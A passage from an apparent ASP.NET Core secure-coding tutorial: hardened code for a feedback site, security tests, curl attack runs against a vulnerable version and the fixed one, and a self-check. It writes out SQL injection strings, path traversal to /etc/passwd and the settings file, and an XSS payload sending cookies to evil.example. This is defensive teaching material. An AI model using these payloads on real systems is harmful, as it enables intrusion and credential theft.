        http.Connection.RemoteIpAddress?.ToString() ?? "unknown",
        _ => new FixedWindowRateLimiterOptions { PermitLimit = 5, Window = TimeSpan.FromMinutes(1) }));
});

var app = builder.Build();
if (!app.Environment.IsDevelopment())
{
    app.UseExceptionHandler();                                                      // F7: problem details, no stack trace
    app.UseHsts();                                                                  // F10: browsers remember to use HTTPS
}
app.UseStatusCodePages();
app.UseHttpsRedirection();                                                          // F10
app.UseSecurityHeaders();                                                           // F10, and F2's second line of defence
app.UseCors();
app.UseRateLimiter();
app.UseAuthentication();
app.UseAuthorization();
app.UseAntiforgery();

using (var scope = app.Services.CreateScope())
    await AppDb.ResetAsync(scope.ServiceProvider.GetRequiredService<AppDb>());

app.MapGet("/", async (AppDb db, HttpContext http, IAntiforgery antiforgery) =>
{
    var entries = await db.Entries.Where(e => e.Published).OrderBy(e => e.Id).ToListAsync();
    var items = string.Concat(entries.Select(e => $"<li><b>{Html.Encode(e.Name)}</b>: {Html.Encode(e.Message)}</li>"));   // F2
    return Html.Page("Feedback", $"""
        <ul>{items}</ul>
        <form method="post" action="/entries">
          {Html.AntiforgeryField(http, antiforgery)}
          <input name="name" placeholder="Your name" maxlength="60"> <input name="message" placeholder="Your feedback" maxlength="500">
          <button>Send</button>
        </form>
        """);
});

// [FromForm] binding means UseAntiforgery checks the token before this code runs (F3).
app.MapPost("/entries", async ([FromForm] string name, [FromForm] string message, AppDb db, TimeProvider clock) =>
{
    if (name.Length is 0 or > 60 || message.Length is 0 or > 500)                   // F2: limits
        return Results.ValidationProblem(new Dictionary<string, string[]> { ["message"] = ["Name up to 60 and feedback up to 500 characters, please."] });
    db.Entries.Add(new Entry { Name = name, Message = message, Published = false, CreatedAt = clock.GetUtcNow().UtcDateTime });   // F2: reviewed first
    await db.SaveChangesAsync();
    return Results.Redirect("/");
});

app.MapGet("/search", async (string q, AppDb db) =>
    q.Length > 100 ? Results.BadRequest() :
    Results.Ok(await db.Entries.Where(e => e.Published && e.Message.Contains(q))    // F1: LINQ sends q as a parameter
        .OrderBy(e => e.Id).Select(e => new { e.Name, e.Message }).ToListAsync()));

app.MapGet("/download", (string name) =>
{
    string folder = Path.Combine(AppContext.BaseDirectory, "files");
    string path = Path.GetFullPath(Path.Combine(folder, name));                    // F5: resolve "..", then check where it went
    if (!path.StartsWith(folder + Path.DirectorySeparatorChar, StringComparison.Ordinal) || !File.Exists(path))
        return Results.NotFound();
    return Results.File(path, "text/plain", Path.GetFileName(path));
});

app.MapGet("/login", (string? returnUrl, HttpContext http, IAntiforgery antiforgery) => Html.Page("Log in", $"""
    <form method="post" action="/login?returnUrl={Html.Encode(Uri.EscapeDataString(returnUrl ?? ""))}">
      {Html.AntiforgeryField(http, antiforgery)}
      <input name="password" type="password" placeholder="Admin password"> <button>Log in</button>
    </form>
    """));

app.MapPost("/login", async ([FromForm] string password, string? returnUrl, HttpContext http, IConfiguration config,
                             ILogger<Program> log) =>
{
    string hash = config["Admin:PasswordHash"] ?? "";                              // F8: a hash, from user secrets or the environment
    if (hash.Length == 0 || new PasswordHasher<string>().VerifyHashedPassword("admin", hash, password) == PasswordVerificationResult.Failed)
    {
        log.LogWarning("Failed admin login from {Address}", http.Connection.RemoteIpAddress);
        return Results.Problem(statusCode: 401, title: "Wrong password");
    }
    var admin = new ClaimsPrincipal(new ClaimsIdentity([new Claim(ClaimTypes.Name, "admin")], CookieAuthenticationDefaults.AuthenticationScheme));
    await http.SignInAsync(admin);
    return Results.Redirect(Html.IsLocalUrl(returnUrl) ? returnUrl! : "/admin");  // F6: only our own pages
}).RequireRateLimiting("login");

app.MapGet("/admin", async (AppDb db, HttpContext http, IAntiforgery antiforgery) =>
{
    string token = Html.AntiforgeryField(http, antiforgery);
    var rows = (await db.Entries.OrderBy(e => e.Id).ToListAsync()).Select(e =>
        $"<p>#{e.Id} {Html.Encode(e.Name)}: {Html.Encode(e.Message)} {(e.Published ? "" : "(waiting)")}" +
        $"<form method=\"post\" action=\"/admin/delete/{e.Id}\">{token}<button>Delete</button></form></p>");
    return Html.Page("Admin", string.Concat(rows));
}).RequireAuthorization();

// F3: the token is checked when an endpoint reads the form, so this one takes the form even though it needs no fields.
app.MapPost("/admin/delete/{id:int}", async (int id, IFormCollection form, AppDb db) =>
{
    await db.Entries.Where(e => e.Id == id).ExecuteDeleteAsync();
    return Results.Redirect("/admin");
}).RequireAuthorization();

app.MapGet("/api/me", (ClaimsPrincipal user) => new { name = user.Identity?.Name, entriesToReview = 1 })
    .RequireAuthorization();                                                        // F4: no CORS policy, so no other site can read it

app.MapGet("/api/entries", async (AppDb db) =>
    await db.Entries.Where(e => e.Published).OrderBy(e => e.Id).Select(e => new { e.Name, e.Message }).ToListAsync())
    .RequireCors("partners");                                                       // F4: public data, for named partner sites

app.Run();
```

`Html.cs` and `SecurityHeaders.cs` are shown above. The settings file has no secrets left:

```json
{
  "ConnectionStrings": { "Feedback": "Data Source=feedback.db" },
  "Cors": { "Origins": [ "https://partner.example" ] },
  "Logging": { "LogLevel": { "Default": "Information", "Microsoft.AspNetCore": "Warning", "Microsoft.EntityFrameworkCore": "Warning" } },
  "AllowedHosts": "*"
}
```

The tests (the test project is set up as in A12):

```csharp
// SiteFactory.cs: the hardened site in memory, as production would run it.
using System.Text.RegularExpressions;
using Microsoft.AspNetCore.Hosting;
using Microsoft.AspNetCore.Identity;
using Microsoft.AspNetCore.Mvc.Testing;

public sealed class SiteFactory : WebApplicationFactory<Program>
{
    public const string AdminPassword = "a test admin passphrase";
    readonly string _db = Path.Combine(Path.GetTempPath(), $"feedback-test-{Guid.NewGuid():N}.db");

    public SiteFactory()
    {
        // HTTPS, on a real-looking host name: HSTS is never sent to "localhost".
        ClientOptions.BaseAddress = new Uri("https://feedback.example");
        ClientOptions.AllowAutoRedirect = false;
    }

    protected override void ConfigureWebHost(IWebHostBuilder builder)
    {
        builder.UseEnvironment("Production");
        builder.UseSetting("ConnectionStrings:Feedback", $"Data Source={_db};Pooling=False");
        builder.UseSetting("Admin:PasswordHash", new PasswordHasher<string>().HashPassword("admin", AdminPassword));
        builder.UseSetting("https_port", "443");
    }

    public override async ValueTask DisposeAsync()
    {
        await base.DisposeAsync();
        File.Delete(_db);
    }

    /// <summary>Loads a page and returns the antiforgery token from its form, as a browser would send it back.</summary>
    public static async Task<string> FormTokenAsync(HttpClient client, string path)
    {
        string html = await client.GetStringAsync(path, TestContext.Current.CancellationToken);
        return Regex.Match(html, "name=\"__RequestVerificationToken\" value=\"([^\"]+)\"").Groups[1].Value;
    }
}
```

```csharp
// SecurityTests.cs: one or more tests for each finding in SECURITY-REVIEW.md.
using System.Net;
using System.Net.Http.Json;

public sealed class SecurityTests : IAsyncLifetime
{
    readonly SiteFactory _site = new();
    static CancellationToken Ct => TestContext.Current.CancellationToken;

    public ValueTask InitializeAsync() => ValueTask.CompletedTask;
    public ValueTask DisposeAsync() => _site.DisposeAsync();

    static FormUrlEncodedContent Form(params (string Key, string Value)[] fields) =>
        new(fields.Select(f => new KeyValuePair<string, string>(f.Key, f.Value)));

    async Task<HttpClient> AdminAsync()
    {
        var client = _site.CreateClient();
        string token = await SiteFactory.FormTokenAsync(client, "/login");
        var login = await client.PostAsync("/login", Form(("password", SiteFactory.AdminPassword), ("__RequestVerificationToken", token)), Ct);
        Assert.Equal(HttpStatusCode.Redirect, login.StatusCode);
        return client;
    }

    [Theory]                                                  // F1
    [InlineData("' OR 1=1 --")]
    [InlineData("'")]
    [InlineData("%' UNION SELECT Id, Name, Message, 1, CreatedAt FROM Entries --")]
    public async Task F1_search_input_is_only_ever_text(string q)
    {
        var found = await _site.CreateClient().GetFromJsonAsync<object[]>($"/search?q={Uri.EscapeDataString(q)}", Ct);
        Assert.Empty(found!);
    }

    [Fact]                                                    // F2
    public async Task F2_posted_markup_is_encoded_and_waits_for_review()
    {
        var client = _site.CreateClient();
        string token = await SiteFactory.FormTokenAsync(client, "/");
        var post = await client.PostAsync("/entries", Form(("name", "<script>alert(1)</script>"), ("message", "hi"), ("__RequestVerificationToken", token)), Ct);
        Assert.Equal(HttpStatusCode.Redirect, post.StatusCode);
        Assert.DoesNotContain("<script>", await client.GetStringAsync("/", Ct));   // not published yet

        string admin = await (await AdminAsync()).GetStringAsync("/admin", Ct);
        Assert.Contains("&lt;script&gt;alert(1)&lt;/script&gt;", admin);
        Assert.DoesNotContain("<script>", admin);
    }

    [Fact]                                                    // F3
    public async Task F3_forms_need_the_token_and_the_cookie_stays_on_this_site()
    {
        var anonymous = await _site.CreateClient().PostAsync("/entries", Form(("name", "x"), ("message", "y")), Ct);
        Assert.Equal(HttpStatusCode.BadRequest, anonymous.StatusCode);

        var admin = await AdminAsync();
        var delete = await admin.PostAsync("/admin/delete/1", Form(), Ct);   // logged in, but no token: what a forged form sends
        Assert.Equal(HttpStatusCode.BadRequest, delete.StatusCode);
        string token = await SiteFactory.FormTokenAsync(admin, "/admin");     // the admin's own page has the token
        var real = await admin.PostAsync("/admin/delete/1", Form(("__RequestVerificationToken", token)), Ct);
        Assert.Equal(HttpStatusCode.Redirect, real.StatusCode);
        Assert.DoesNotContain("Lovely café", await admin.GetStringAsync("/admin", Ct));

        var client = _site.CreateClient();
        token = await SiteFactory.FormTokenAsync(client, "/login");
        var login = await client.PostAsync("/login", Form(("password", SiteFactory.AdminPassword), ("__RequestVerificationToken", token)), Ct);
        string cookie = login.Headers.GetValues("Set-Cookie").Single(c => c.StartsWith(".AspNetCore.Cookies", StringComparison.Ordinal));
        Assert.Contains("samesite=strict", cookie);
        Assert.Contains("secure", cookie);
        Assert.Contains("httponly", cookie);
    }

    [Theory]                                                  // F4
    [InlineData("/api/me", "https://evil.example", null)]
    [InlineData("/api/entries", "https://evil.example", null)]
    [InlineData("/api/entries", "https://partner.example", "https://partner.example")]
    public async Task F4_only_named_sites_may_read_across_origins(string path, string origin, string? allowed)
    {
        var client = await AdminAsync();
        var request = new HttpRequestMessage(HttpMethod.Get, path) { Headers = { { "Origin", origin } } };
        var response = await client.SendAsync(request, Ct);
        response.Headers.TryGetValues("Access-Control-Allow-Origin", out var values);
        Assert.Equal(allowed, values?.Single());
        Assert.False(response.Headers.Contains("Access-Control-Allow-Credentials"));
    }

    [Theory]                                                  // F5
    [InlineData("../appsettings.json")]
    [InlineData("../../../../etc/passwd")]
    [InlineData("/etc/passwd")]
    [InlineData("files/../../appsettings.json")]
    public async Task F5_downloads_stay_in_the_files_folder(string name)
    {
        var response = await _site.CreateClient().GetAsync($"/download?name={Uri.EscapeDataString(name)}", Ct);
        Assert.Equal(HttpStatusCode.NotFound, response.StatusCode);
    }

    [Fact]
    public async Task F5_real_files_still_download() =>
        Assert.StartsWith("Opening hours", await _site.CreateClient().GetStringAsync("/download?name=menu.txt", Ct));

    [Theory]                                                  // F6
    [InlineData("https://evil.example/", "/admin")]
    [InlineData("//evil.example/", "/admin")]
    [InlineData("/\\evil.example/", "/admin")]
    [InlineData("/admin?page=2", "/admin?page=2")]
    public async Task F6_login_only_redirects_to_this_site(string returnUrl, string expected)
    {
        var client = _site.CreateClient();
        string token = await SiteFactory.FormTokenAsync(client, "/login");
        var login = await client.PostAsync($"/login?returnUrl={Uri.EscapeDataString(returnUrl)}",
            Form(("password", SiteFactory.AdminPassword), ("__RequestVerificationToken", token)), Ct);
        Assert.Equal(expected, login.Headers.Location?.OriginalString);
    }

    [Fact]                                                    // F7
    public async Task F7_errors_show_no_internals()
    {
        var response = await _site.CreateClient().GetAsync("/search", Ct);   // q is missing
        string body = await response.Content.ReadAsStringAsync(Ct);
        Assert.Equal(HttpStatusCode.BadRequest, response.StatusCode);
        Assert.DoesNotContain("Program.cs", body);
        Assert.DoesNotContain(" at ", body);
    }

    [Fact]                                                    // F8
    public void F8_no_secrets_in_the_settings_file()
    {
        string settings = File.ReadAllText(Path.Combine(AppContext.BaseDirectory, "appsettings.json"));
        Assert.DoesNotContain("Password", settings, StringComparison.OrdinalIgnoreCase);
    }

    [Fact]                                                    // F9
    public async Task F9_password_guessing_is_slowed_down()
    {
        var client = _site.CreateClient();
        string token = await SiteFactory.FormTokenAsync(client, "/login");
        var codes = new List<HttpStatusCode>();
        for (int i = 0; i < 6; i++)
            codes.Add((await client.PostAsync("/login", Form(("password", $"guess {i}"), ("__RequestVerificationToken", token)), Ct)).StatusCode);
        Assert.Equal([.. Enumerable.Repeat(HttpStatusCode.Unauthorized, 5), HttpStatusCode.TooManyRequests], codes);
    }

    [Fact]                                                    // F10
    public async Task F10_https_only_with_security_headers()
    {
        var http = _site.CreateClient(new() { BaseAddress = new Uri("http://feedback.example"), AllowAutoRedirect = false });
        var redirect = await http.GetAsync("/", Ct);
        Assert.Equal(HttpStatusCode.TemporaryRedirect, redirect.StatusCode);
        Assert.Equal("https://feedback.example/", redirect.Headers.Location?.ToString());

        var page = await _site.CreateClient().GetAsync("/", Ct);
        Assert.True(page.Headers.Contains("Strict-Transport-Security"));
        Assert.Contains("script-src 'self'", page.Headers.GetValues("Content-Security-Policy").Single());
        Assert.Equal("nosniff", page.Headers.GetValues("X-Content-Type-Options").Single());
    }
}
```

```text
$ dotnet test
Running tests from /Users/you/code/Feedback/Feedback.Tests/bin/Debug/net10.0/Feedback.Tests.dll (net10.0|x64)
/Users/you/code/Feedback/Feedback.Tests/bin/Debug/net10.0/Feedback.Tests.dll (net10.0|x64) passed (6s 992ms)
Test run summary: Passed!
  total: 21
  failed: 0
  succeeded: 21
  skipped: 0
  duration: 7s 283ms
```

The attacks against the vulnerable site, all together:

```text
# F1: SQL injection. A normal search, then one that rewrites the query:
$ curl -s -G http://localhost:5200/search --data-urlencode "q=coffee"
[{"name":"Ada","message":"Lovely café, great coffee."}]
$ curl -s -G http://localhost:5200/search --data-urlencode "q=' OR 1=1 --"
[{"name":"Ada","message":"Lovely café, great coffee."},{"name":"Grace","message":"The wifi password on the wall is out of date."},{"name":"Linus","message":"Please refund order 4411 to card ending 0119, and call me on 555-0100."}]
# F7: one quote breaks the SQL, and the error page shows the error and where the code is:
$ curl -s -G http://localhost:5200/search --data-urlencode "q='" | grep -o -e "SQLite Error 1: [^<]*" -e "Feedback.Vulnerable/Program.cs:line [0-9]*" | sort -u
Feedback.Vulnerable/Program.cs:line 50
SQLite Error 1: 'unrecognized token: "'
# F5 and F8: a path with ".." walks out of the files folder, to the settings and the admin password:
$ curl -s "http://localhost:5200/download?name=menu.txt"
Opening hours: 8 to 6, every day.
$ curl -s "http://localhost:5200/download?name=../appsettings.json"
{
  "ConnectionStrings": { "Feedback": "Data Source=feedback.db" },
  "Admin": { "Password": "letmein2026" },
  "Logging": { "LogLevel": { "Default": "Information", "Microsoft.AspNetCore": "Warning", "Microsoft.EntityFrameworkCore": "Warning" } },
  "AllowedHosts": "*"
}
# F2: a script, posted as a name, goes straight onto the page for every visitor:
$ curl -s -o /dev/null -w "%{http_code}\n" http://localhost:5200/entries --data-urlencode "name=<script>new Image().src='https://evil.example/?c='+document.cookie</script>" --data-urlencode "message=Great!"
302
$ curl -s http://localhost:5200/ | grep -o "<li><b><script>.*</script>"
<li><b><script>new Image().src='https://evil.example/?c='+document.cookie</script>
# F6: log in through a link from an attacker, and land on their site:
$ curl -s -i -c cookies.txt "http://localhost:5200/login?returnUrl=https://evil.example/login" -d "password=letmein2026" | grep -i -e "^HTTP" -e "^location" -e "^set-cookie" | sed -E 's/(Cookies=.{12})[^;]*/\1.../'
HTTP/1.1 302 Found
Location: https://evil.example/login
Set-Cookie: .AspNetCore.Cookies=CfDJ8N0Wzllv...; path=/; samesite=none; httponly
# F4: any website may read the admin's data with the admin's cookie:
$ curl -s -i -b cookies.txt -H "Origin: https://evil.example" http://localhost:5200/api/me | grep -i -e "^HTTP" -e "^access-control" -e "^{"
HTTP/1.1 200 OK
Access-Control-Allow-Credentials: true
Access-Control-Allow-Origin: https://evil.example
{"name":"admin","entriesToReview":1}
# F3: a delete with the cookie and nothing else is accepted, so a form on any site can do it:
$ curl -s -i -b cookies.txt -X POST http://localhost:5200/admin/delete/1 | grep -i -e "^HTTP" -e "^location"
HTTP/1.1 302 Found
Location: /admin
# F9: guess the password as often as you like:
$ for i in $(seq 20); do curl -s -o /dev/null -w "%{http_code} " http://localhost:5200/login -d "password=guess$i"; done; echo
401 401 401 401 401 401 401 401 401 401 401 401 401 401 401 401 401 401 401 401
# F10: plain HTTP, and none of the protective headers:
$ curl -s -D - -o /dev/null http://localhost:5200/
HTTP/1.1 200 OK
Content-Length: 460
Content-Type: text/html
Date: Tue, 22 Dec 2026 04:36:12 GMT
Server: Kestrel
```

And against the fixed site, run in Production with the hash in an environment variable (`Admin__PasswordHash`):

```text
# F1: the injection is now just text to search for:
$ curl -sk -G https://localhost:5201/search --data-urlencode "q=coffee"
[{"name":"Ada","message":"Lovely café, great coffee."}]
$ curl -sk -G https://localhost:5201/search --data-urlencode "q=' OR 1=1 --"
[]
# F7: a bad request gets a short problem, with no internals:
$ curl -sk https://localhost:5201/search
{"type":"https://tools.ietf.org/html/rfc9110#section-15.5.1","title":"Bad Request","status":400,"traceId":"00-107ea16da29283da8b7f58c81fe48c30-b772d6f327631ed3-00"}
# F5: ".." can't leave the files folder:
$ curl -sk "https://localhost:5201/download?name=menu.txt"
Opening hours: 8 to 6, every day.
$ curl -sk -o /dev/null -w "%{http_code}\n" "https://localhost:5201/download?name=../appsettings.json"
404
# F3: a form without the antiforgery token is refused:
$ curl -sk -o /dev/null -w "%{http_code}\n" https://localhost:5201/entries --data-urlencode "name=<script>alert(1)</script>" --data-urlencode "message=Great!"
400
# F2 and F6: with a token (a real visitor's browser has one), the entry is saved, waits for review, and is encoded on the admin page:
$ TOKEN=$(curl -sk -c jar.txt https://localhost:5201/ | grep -o 'name="__RequestVerificationToken" value="[^"]*"' | cut -d'"' -f4); curl -sk -o /dev/null -w "%{http_code}\n" -b jar.txt https://localhost:5201/entries --data-urlencode "name=<script>alert(1)</script>" --data-urlencode "message=Great!" --data-urlencode "__RequestVerificationToken=$TOKEN"
302
$ curl -sk https://localhost:5201/ | grep -c "alert"
0
$ TOKEN=$(curl -sk -c jar.txt -b jar.txt https://localhost:5201/login | grep -o 'name="__RequestVerificationToken" value="[^"]*"' | cut -d'"' -f4); curl -sk -i -c jar.txt -b jar.txt "https://localhost:5201/login?returnUrl=https://evil.example/login" --data-urlencode "password=a long admin passphrase" --data-urlencode "__RequestVerificationToken=$TOKEN" | grep -i -e "^HTTP" -e "^location" -e "^set-cookie: .aspnetcore.cookies" | sed -E 's/(Cookies=.{12})[^;]*/\1.../'
HTTP/2 302
location: /admin
set-cookie: .AspNetCore.Cookies=CfDJ8N0Wzllv...; path=/; secure; samesite=strict; httponly
$ curl -sk -b jar.txt https://localhost:5201/admin | grep -o "#4 .*(waiting)"
#4 &lt;script&gt;alert(1)&lt;/script&gt;: Great! (waiting)
# F4: no CORS headers for other sites, so their pages can't read the answer:
$ curl -sk -i -b jar.txt -H "Origin: https://evil.example" https://localhost:5201/api/me | grep -i -e "^HTTP" -e "^access-control" -e "^{"
HTTP/2 200
{"name":"admin","entriesToReview":1}
$ curl -sk -i -H "Origin: https://partner.example" https://localhost:5201/api/entries | grep -i -e "^HTTP" -e "^access-control"
HTTP/2 200
access-control-allow-origin: https://partner.example
# F10: HTTP redirects to HTTPS, and every answer carries the headers:
$ curl -s -o /dev/null -w "%{http_code} %{redirect_url}\n" http://localhost:5200/
307 https://localhost:5201/
$ curl -sk -D - -o /dev/null https://localhost:5201/ | grep -iv -e "^date" -e "^set-cookie" -e "^content-length"
HTTP/2 200
content-type: text/html; charset=utf-8
server: Kestrel
cache-control: no-cache, no-store
pragma: no-cache
x-frame-options: SAMEORIGIN
content-security-policy: default-src 'self'; script-src 'self'; object-src 'none'; base-uri 'none'; form-action 'self'; frame-ancestors 'none'
x-content-type-options: nosniff
referrer-policy: strict-origin-when-cross-origin
permissions-policy: camera=(), microphone=(), geolocation=()
# F9: five tries a minute; the admin's login above was the first, so the fifth guess is refused:
$ TOKEN=$(curl -sk -c guess.txt https://localhost:5201/login | grep -o 'name="__RequestVerificationToken" value="[^"]*"' | cut -d'"' -f4); for i in $(seq 6); do curl -sk -o /dev/null -w "%{http_code} " -b guess.txt https://localhost:5201/login --data-urlencode "password=guess$i" --data-urlencode "__RequestVerificationToken=$TOKEN"; done; echo
401 401 401 401 429 429
```
:::

> [!CHALLENGE]
> Run a scanner against both versions and compare what it finds with your review. OWASP ZAP is free: its baseline scan (`docker run -t ghcr.io/zaproxy/zaproxy:stable zap-baseline.py -t <url>`) checks headers, cookies and more without attacking. Which of the ten findings does it report, which does it miss, and why can't a scanner find F1 or F5 without being told where to look?

## Quick reference

| Risk | In ASP.NET Core |
|---|---|
| SQL injection | LINQ, or `FromSql($"... {value}")`; never `FromSqlRaw` with outside values |
| XSS | Razor/Blazor encode by default; in strings, `HtmlEncoder.Default.Encode`; a CSP without `'unsafe-inline'` |
| CSRF | `AddAntiforgery()`, `app.UseAntiforgery()`, forms read with `[FromForm]`; cookies `SameSite=Lax` or `Strict` |
| CORS | `AddCors(o => o.AddPolicy("name", p => p.WithOrigins(...)))`, `.RequireCors("name")`; never any origin with credentials |
| Path traversal | `Path.GetFullPath`, then check it starts with the folder |
| Open redirect | `LocalRedirect`, `Url.IsLocalUrl`, or your own `IsLocalUrl` |
| Error details | developer page only in Development; `UseExceptionHandler()` + `AddProblemDetails()` |
| Password storage | `PasswordHasher<T>` (PBKDF2), or Identity |
| Secrets | user secrets in development; environment variables or a vault in production |
| Login guessing | `AddRateLimiter`, `.RequireRateLimiting("login")`; lockout (A11) |
| HTTPS | `UseHttpsRedirection()`, `UseHsts()`, `CookieSecurePolicy.Always` |
| Headers | `Content-Security-Policy`, `X-Content-Type-Options: nosniff`, `Referrer-Policy`, `Permissions-Policy` |

## Self-check

**Q1.** Why does a LINQ query stop SQL injection when string concatenation doesn't?

:::answer
EF Core sends LINQ values as parameters, separately from the SQL text, so the database treats them only as data. Concatenation puts the value *into* the SQL text, where quotes and keywords in it change the query itself.
:::

**Q2.** Encoding stops stored XSS. What does it actually do to `<script>`, and why does that work?

:::answer
It turns the characters that mean something in HTML into entities: `<script>` becomes `&lt;script&gt;`. The browser shows those as the characters `<script>` but never reads them as a tag, so the text stays text.
:::

**Q3.** How does an antiforgery token stop CSRF, given that the attacker's form makes the browser send the victim's cookies?

:::answer
The server requires a random token in the form that matches the visitor's session. The attacker's site can make the browser send a request, but the same-origin policy stops it reading your pages, so it can't learn the token to put in its forged form.
:::

**Q4.** A team "fixed" CORS errors with `SetIsOriginAllowed(_ => true).AllowCredentials()`. What did they actually do?

:::answer
They let every website make requests with the user's cookies and read the responses, which switches off the same-origin policy for their site. Any page a logged-in user visits can act as that user and read their data. The fix is to name the origins that need access, and to allow credentials only if those sites truly need them.
:::

**Q5.** Why is `Path.Combine(folder, name)` not enough to keep downloads inside `folder`?

:::answer
`name` can contain `..` segments that climb out of the folder, and if it's an absolute path, `Path.Combine` ignores `folder` and returns `name` unchanged. Resolve the result with `Path.GetFullPath`, then check that it still starts with the folder's full path.
:::
